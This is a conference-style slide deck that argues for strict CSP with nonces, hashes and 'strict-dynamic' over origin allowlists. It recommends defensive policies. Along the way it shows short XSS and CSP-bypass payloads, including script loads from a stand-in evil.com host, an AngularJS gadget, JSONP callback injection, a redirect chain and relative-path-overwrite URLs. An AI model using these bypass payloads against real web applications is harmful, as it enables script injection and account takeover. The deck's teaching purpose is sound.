---
title: Strict CSP (strict-dynamic) vs allowlist
layout: center
class: text-center
---

# Strict CSP (strict-dynamic) 
# vs 
# allowlist

---
title: History
layout: two-cols-header
hide: true
---

# History

::left::

<v-clicks>

* 2011: Early browser support
    * X-Content-Security-Policy, X-Webkit-CSP
* 2012: [CSPv1](https://www.w3.org/TR/2012/CR-CSP-20121115/) 
    * allowlist
* 2016: [CSPv2](https://www.w3.org/TR/CSP2/) 
    * nonces/hashes
* 2016: CSP Is Dead, Long Live CSP [1]
* 2018: [CSPv3](https://www.w3.org/TR/CSP3/) 
    * 'strict-dynamic'

</v-clicks>

::right::

<div class="flex flex-col gap-4">

<div v-click="2">

```yaml
script-src:
    'self'
    https://cdn.com
    https://api.weather.com
```

</div>

<div v-click="3">

```yaml
script-src:
    'nonce-random123'
    'sha256-abc123'
```    

</div>

<div v-click="5">

```yaml
script-src:
    'nonce-random123'
    'strict-dynamic'
```    

</div>

</div>


<div class="absolute bottom-4 left-8 text-sm">
[1] https://dl.acm.org/doi/pdf/10.1145/2976749.2978363
</div>


---
title: Allowlist Background
---

# Allowlist

### Content-Security-Policy

```yaml
script-src:
    'self'
    https://cdn.com
    https://api.weather.com
```    

<div class="h-4"></div>

### Browser Result

| Script | Result |
| --- | --- |
| <span v-click>`/script.js`</span> | <span v-click>✅</span> |
| <span v-click>`https://cdn.com/script.js`</span> | <span v-click>✅</span> |
| <span v-click>`https://evil.com/evil.js`</span> | <span v-click>❌</span> |
| <span v-click> `<script>doThing()</script>` </span> | <span v-click> ❌</span> |

---
title: Allowlist Issues Outline
layout: two-cols-header
---

# Allowlist Issues

::left::

## Bypasses
 
* Lax Origins
* Content Hosting
* JSONP
* Redirect Attacks
* Relative Path Overwrite

::right::

## Dynamic Sub-Scripts

* Google Tag Manager
* Fourth Party Scripts

## Maintenance  

* Two sources of truth

---
title: Bypass Scenario
---

# Bypass Scenario

* An attacker has found an XSS in your web app
    * Reflected 
    `https://myapp.com?errorMsg=<script>alert(1)</script>`
* But, they are currently blocked by CSP!
* Ideally they would be able to load `<script src="//evil.com/evil.js"></script>` 
* So they need to find a way around CSP to execute their exploit script
    * Account Takeover
    * Exfil data
    * Perform Actions (crypto transfer)
    * Persistence 



---
title: Allowlist Issues - Lax Origin Bypass
---

# Allowlist Issues: Lax Origin Bypass

### Policy

```yaml
script-src:
    'self'
    https://cdn.com
    https://api.weather.com
```    

### Description
* Allowing a CDN allows an attacker to load any script on that CDN
* Some libraries have 'side-effects' when loaded that lead to arbitrary execution

<div v-click>

### Example
```html
<ng-app ng-csp ng-click=$event.view.alert(1337)>
<script src=//cdn.com/angularjs/1.0.8/angular.js></script> [1]
```

</div>

<div class="absolute bottom-4 left-8 text-sm">
[1] https://github.com/cure53/XSSChallengeWiki/wiki/H5SC-Minichallenge-3:-%22Sh*t,-it's-CSP!%22
</div>


---
title: Allowlist Issues - Content Hosting
---

# Allowlist Issues: Content Hosting

### CDN Upload
* Some CDNs will host arbitrary content, so just upload evil.js
   * jsDelivr will host any github repo

```html
<script src=//cdn.com/github/evil/evil.js></script>
```

<div v-click>

### Self Upload
* Some services allow uploaded content (profile pictures, attachments, etc)
    * There's some restrictions depending on content-type
* 'self' is usually allowed, so any content on same origin

```html
<script src=/user-uploads/my-profile-pic.png.js></script>
```

</div>

---
title: Allowlist Issues - JSONP
---

# Allowlist Issues: JSONP

* JSONP allows you to reflect content, creating arbitrary scripts

Normal usage:

```
https://api.weather.com/get_data.php?jsonp=process_data

process_data({"weather_data": [1,2,3]})
```

<div v-click>

Attacker Usage:

```
https://api.weather.com/get_data.php?jsonp=alert(1);process_data

alert(1);process_data({"weather_data": [1,2,3]})
```

</div>

---
title: Allowlist Issues - Redirects
---

# Allowlist Issues: Redirects

```yaml
script-src:
    https://cdn.com/jquery.js
    https://api.weather.com
```    

* Redirects only check host rules, due to privacy leaking concerns

<div v-click>

Attacker Usage

```
https://api.weather.com/?redirect=https://cdn.com/old_vulnerable_angular.js
```

</div>


<div class="absolute bottom-4 left-8 text-sm">
https://www.w3.org/TR/CSP3/#source-list-paths-and-redirects
</div>

---
title: Allowlist Issues - RPO
---

# Allowlist Issues: Relative Path Overwrite

```yaml
script-src:
    https://cdn.com/scripts/react/
    https://api.weather.com
```    

* Parser differential attack
* Depends on browser/server

<div v-click>

```html
<script src="https://cdn.com/scripts/react/..%2fangular%2fangular-old-vuln.js"></script>
```

* Browser reads `..%2fangular%2fangular-old-vuln.js` as a single file
* Server reads `../angular/angular-old-vuln.js`

</div>

---
title: Allowlist Issues - Dynamic Loaders
---

# Allowlist Issues - Dynamic Loads

* Scripts such as Google Tag Manager will sometimes load other remote scripts
    * https://www.googletagmanager.com/gtm.js
        * https://another-domain.com/abc.js
        * https://yet-another-domain.com/abc.js

* Some marketing scripts will also load arbitrary scripts from their own unique hosts. 
* Each host/path needs to be allowed

---
title: Allowlist Issues
class: text-center
layout: center
---

# Whitelisting on Origins is too brittle

---
title: Strict CSP
layout: two-cols-header
layoutClass: gap-x-8
---

# Strict CSP

::left::

### Content-Security-Policy:

```yaml {all|2|3|4|5|6|all}
  script-src 
    'sha256-abc123' 'nonce-random123' 
    'strict-dynamic' 
    https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none';
  report-uri /csp
```

::right::

<ul class="mt-8">
  <li v-click="1">
    Hashes/Nonces instead of origins to bootstrap trust
  </li>
  <li v-click="2">'strict-dynamic' for fourth party resources</li>
  <li v-click="3">Backwards compatibility (CSPv3 2018)</li>
  <li v-click="4">object-src legacy plugin attacks</li>
  <li v-click="5">base-uri base offset attacks</li>
</ul>


<div class="absolute bottom-4 left-8 text-sm">
[1] https://dl.acm.org/doi/pdf/10.1145/2976749.2978363
</div>

---
title: CSP Nonces
---

# CSP Nonces

### Policy

```yaml
script-src:
    'nonce-abc123'
```

### HTML

```html
<script nonce="abc123" src='https://cdn.com/jquery.js'></script>
<script nonce="abc123">doTheThing();</script>
```

* On each request we generate a new random nonce, and then put it in both our policy and HTML
* If an attacker wants to inject some javascript, they need to guess that token
* Operationally nice that updates only happen in one place
* Requires being able to generate this unique token per request and insert it into index.html

---
title: CSP Hashes
---

# CSP Hashes

### Policy

```yaml
script-src: 
    'sha256-abc123'
```

### HTML
```html
<script>doTheThing()</script> <!-- sha256-abc123 -->
```

* If you can't do nonces, you can use hashes (SPAs/static content)
* Hash the raw string contents and include it in the policy

---
title: Dynamic Loading - Nonce Propagation
---

# Dynamic Loading

### Nonce Propagation

* What about Google Tag Manager?

`Tag Manager will then propagate the nonce to any scripts that it adds to the page.`

```js
function loadScript(src) {
  const script = document.createElement('script');
  script.src = src;

  // Read the active nonce from an existing script on the page
  const nonce = document.querySelector('script[nonce]')?.nonce;
  if (nonce) {
    script.nonce = nonce;
  }

  document.head.appendChild(script);
}
```

<div class="absolute bottom-4 left-8 text-sm">
https://developers.google.com/tag-platform/security/guides/csp
</div>

---
title: Dynamic Loading - 'strict-dynamic'
---

# 'strict-dynamic'

<div class="grid grid-cols-2 gap-4 items-center">
<div>

* What about hashes / external scripts without nonce propagation?
    * (Monkey-patch createElement...)
* 'strict-dynamic' propagates trust through the scripts it loads

</div>
<div class="flex justify-center">

```mermaid {scale: 0.75}
flowchart LR
  T["tag.js (nonce) ✅"] -->|createElement| V1["//tracking2/vendor1.js ✅"]
  T -->|createElement| V2["//tracking3/vendor2.js ✅"]
  E["evil.js (no nonce)"] -.-> B["Blocked ❌"]
```

</div>
</div>

<div v-click class="mt-2">

| Allowed | Script | Reason |
| --- | --- | --- |
| ✅ | `<script nonce='abc123' src='//vendor/tag.js'>` | nonce |
| ✅ | `tag.js -> createElement('https://vendor2/vendor1.js')` | strict-dynamic |
| ❌ | `<script src='/evil.js'>` | Blocked |

</div>

---
title: Strict CSP Issues
---

# Strict CSP Issues

* Requires more upfront work
* 'strict-dynamic' requires using document.createElement, not legacy document.write / innerHTML
* Dynamic loader exploitation [1]
    * loadScript("http://cdn.com/script?v=" + window.location.search.version)
    * page?version=../../evil.js
* DOM XSS possible, for example if the page already includes bootstrap 3 (via jQuery)
    * `<div data-toggle="tooltip" title="<script>evil()</script>">`
* May introduce some operational difficulties 
    * SPA sub resource loading
    * CDNs with any dynamic inline data

<div class="absolute bottom-4 left-8 text-sm">
https://www.slcyber.io/research/a-jpeg-a-race-and-a-ghost-breaking-discourses-image-pipeline
</div>

---
title: Strict CSP
---

# Strict CSP Backwards Compatibility

```yaml
Content-Security-Policy:
  script-src 'nonce-abc123' 'strict-dynamic' https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none';
  report-uri /csp
```

* Hashes and Nonces disable 'unsafe-inline'
* 'strict-dynamic' disables source allowlists (including: self, *, https:)
* All modern browsers support strict-dynamic/nonces/hashes
    * If you don't want garbage report-uri reports, you can include the backwards compatibility 

---
title: Both
---

# Why not both?

```yaml
Content-Security-Policy:
  script-src 'nonce-abc123' 'strict-dynamic' https: 'unsafe-inline';
Content-Security-Policy:
  script-src 'self' https://cdn.com/script.js
```

* When multiple policies are specified (through separate headers or comma), checks must pass all policies
* So javascript will only be executed if it both has a nonce/strict-dynamic, and is either from self or cdn.com/script.js.


---
title: Conclusion
---

# Conclusion

<v-clicks>

* **Allowlists are brittle** — CDNs, JSONP, redirects, and dynamic loaders make them hard to secure and maintain
* **Use Strict CSP (`'strict-dynamic'`) where possible**
  * Server-rendered apps → **Nonces** + `'strict-dynamic'`
  * Static apps / SPAs → **Hashes** + `'strict-dynamic'` (or edge-injected nonces)
* **Defense in depth** — Pair Strict CSP with a second allowlist policy if you can manage the maintenance
* **Test your policy** — [Google CSP Evaluator](https://csp-evaluator.withgoogle.com/)

</v-clicks>
    * Less bypasses, less continued maintenance
* stuart@csper.io with questions, comments, concerns! 